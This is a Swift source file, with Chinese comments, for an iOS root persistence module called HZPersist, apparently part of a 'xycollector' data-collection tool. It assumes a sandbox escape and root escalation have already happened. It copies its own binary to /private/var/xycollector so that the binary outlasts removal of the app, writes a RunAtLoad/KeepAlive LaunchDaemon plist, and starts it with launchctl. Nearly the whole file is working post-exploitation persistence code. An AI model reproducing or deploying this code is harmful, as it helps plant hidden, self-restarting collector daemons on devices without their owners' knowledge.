// HZPersist — Root 持久化模块
// 前提：HZRoot 已把本进程 uid/gid 写成 0，并且已把 ucred->cr_label 的 sandbox 指针清掉。
// 做法：把自身可执行文件复制到 /private/var/xycollector/xycollectord，
//       在 LaunchDaemons 目录写 com.xycollector.persist.plist（RunAtLoad + KeepAlive），
//       再 launchctl bootstrap system 立即拉起（失败则退回旧版 load -w）。
// 说明：stock iOS 的 rootfs 是封签只读的，/Library/LaunchDaemons 通常不可写；
//       越狱环境（/var/jb/Library/LaunchDaemons）才可能成功。写入失败会如实记日志。
import Foundation

enum HZPersist {
    static let label = "com.xycollector.persist"
    static let dir = "/private/var/xycollector"
    static let bin = dir + "/xycollectord"
    static let jbPlist = "/var/jb/Library/LaunchDaemons/\(label).plist"
    static let systemPlist = "/Library/LaunchDaemons/\(label).plist"

    /// 返回是否至少写成了一个 LaunchDaemon plist 并尝试拉起。
    static func install(log: (String) -> Void) -> Bool {
        func emit(_ s: String) { log(s) }

        guard getuid() == 0 else {
            emit("Persist: 非 root（uid=\(getuid())），跳过")
            return false
        }
        let fm = FileManager.default
        guard let exe = Bundle.main.executablePath, !exe.isEmpty else {
            emit("Persist: executablePath 取不到")
            return false
        }

        // 1) 复制自身可执行文件到持久位置（App 卸载后这份还在）
        do {
            if !fm.fileExists(atPath: dir) {
                try fm.createDirectory(atPath: dir, withIntermediateDirectories: true, attributes: nil)
            }
            if fm.fileExists(atPath: bin) { try fm.removeItem(atPath: bin) }
            try fm.copyItem(atPath: exe, toPath: bin)
            try? fm.setAttributes([.posixPermissions: 0o755], ofItemAtPath: bin)
            emit("Persist: binary copied -> \(bin)")
        } catch {
            emit("Persist: copy err \(error.localizedDescription)")
            return false
        }

        // 2) LaunchDaemon plist（RunAtLoad + KeepAlive）
        let job: [String: Any] = [
            "Label": label,
            "ProgramArguments": [bin],
            "RunAtLoad": true,
            "KeepAlive": true,
            "ThrottleInterval": 30,
            "ProcessType": "Background"
        ]
        guard let plistData = try? PropertyListSerialization.data(fromPropertyList: job, format: .xml, options: 0) else {
            emit("Persist: plist 序列化失败")
            return false
        }

        var wrote: [String] = []
        for p in [jbPlist, systemPlist] {
            let d = (p as NSString).deletingLastPathComponent
            if !fm.fileExists(atPath: d) { continue }
            do {
                try plistData.write(to: URL(fileURLWithPath: p))
                try? fm.setAttributes([.posixPermissions: 0o644], ofItemAtPath: p)
                wrote.append(p)
                emit("Persist: plist -> \(p)")
            } catch {
                emit("Persist: write \(p) err \(error.localizedDescription)")
            }
        }
        guard let target = wrote.first else {
            emit("Persist: 无可写的 LaunchDaemons 目录（rootfs 封签只读 / 未越狱）——未持久化")
            return false
        }

        // 3) 立即拉起
        let rc = spawn("/bin/launchctl", ["/bin/launchctl", "bootstrap", "system", target])
        emit("Persist: launchctl bootstrap rc=\(rc)")
        if rc != 0 {
            let rc2 = spawn("/bin/launchctl", ["/bin/launchctl", "load", "-w", target])
            emit("Persist: launchctl load rc=\(rc2)")
        }
        return true
    }

    static func spawn(_ path: String, _ args: [String]) -> Int32 {
        var argv: [UnsafeMutablePointer<CChar>?] = args.map { strdup($0) } + [nil]
        defer { for a in argv { if let a = a { free(a) } } }
        var pid: pid_t = 0
        let rc = argv.withUnsafeMutableBufferPointer { buf -> Int32 in
            posix_spawn(&pid, path, nil, nil, buf.baseAddress, environ)
        }
        return rc
    }
}
